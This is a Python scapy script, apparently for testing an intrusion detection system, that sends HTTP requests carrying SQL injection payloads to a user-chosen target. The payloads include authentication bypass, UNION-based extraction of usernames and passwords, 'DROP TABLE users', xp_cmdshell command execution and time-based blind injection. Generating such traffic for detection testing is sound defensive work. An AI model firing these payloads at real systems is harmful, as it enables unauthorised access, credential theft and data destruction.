"""
SQL Injection Attack Simulation
Simulates various SQL injection techniques in HTTP traffic
"""
from scapy.all import IP, TCP, Raw, send
import time
import urllib.parse

def send_http_request(target, port, payload):
    """Send HTTP GET request with SQL injection payload"""
    http_request = f"GET /login?username={payload}&password=test HTTP/1.1\r\n"
    http_request += f"Host: {target}\r\n"
    http_request += "User-Agent: Mozilla/5.0\r\n"
    http_request += "Connection: close\r\n\r\n"
    
    pkt = IP(dst=target)/TCP(dport=port, flags="PA")/Raw(load=http_request.encode())
    send(pkt, verbose=0)


def simulate_sql_injection_attacks(target="127.0.0.1", port=80):
    """
    Simulate various SQL injection attack patterns
    """
    print("[*] Simulating SQL Injection Attacks")
    print(f"[*] Target: {target}:{port}")
    
    # Common SQL injection payloads
    payloads = [
        "' OR '1'='1",  # Classic authentication bypass
        "admin'--",  # Comment-based injection
        "' UNION SELECT NULL, username, password FROM users--",  # UNION-based
        "'; DROP TABLE users--",  # Destructive injection
        "' OR 1=1#",  # Hash comment
        "admin' OR '1'='1' /*",  # Multi-line comment
        "1' AND 1=CONVERT(int, (SELECT @@version))--",  # Error-based
        "' OR 'x'='x",  # Alternative boolean
        "1'; EXEC xp_cmdshell('dir')--",  # Command execution
        "' UNION SELECT NULL, NULL, NULL--",  # Column enumeration
    ]
    
    print(f"[*] Sending {len(payloads)} SQL injection attempts...")
    
    for i, payload in enumerate(payloads, 1):
        print(f"  [{i}/{len(payloads)}] {payload[:50]}...")
        send_http_request(target, port, urllib.parse.quote(payload))
        time.sleep(0.5)
    
    print(f"[✓] SQL injection simulation completed")


def simulate_blind_sqli(target="127.0.0.1", port=80):
    """Simulate blind SQL injection with time-based techniques"""
    print("\n[*] Simulating Blind SQL Injection (Time-Based)")
    
    payloads = [
        "1' AND SLEEP(5)--",
        "1' WAITFOR DELAY '00:00:05'--",
        "1' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--",
    ]
    
    for payload in payloads:
        print(f"  Sending: {payload}")
        send_http_request(target, port, urllib.parse.quote(payload))
        time.sleep(0.3)
    
    print(f"[✓] Blind SQL injection simulation completed")


def main():
    print("="*60)
    print("SQL INJECTION ATTACK SIMULATION")
    print("="*60)
    
    target = input("\nEnter target IP [127.0.0.1]: ").strip() or "127.0.0.1"
    port = input("Enter target port [80]: ").strip() or "80"
    port = int(port)
    
    print("\nSelect injection type:")
    print("  [1] Classic SQL Injection")
    print("  [2] Blind SQL Injection")
    print("  [3] Both")
    
    choice = input("Choice [1-3]: ").strip() or "1"
    
    if choice in ["1", "3"]:
        simulate_sql_injection_attacks(target, port)
    
    if choice in ["2", "3"]:
        simulate_blind_sqli(target, port)
    
    print("\n" + "="*60)
    print("SIMULATION COMPLETED - Check IDS for alerts")
    print("="*60)


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\n\n[*] Simulation interrupted")
    except Exception as e:
        print(f"\n[!] Error: {e}")
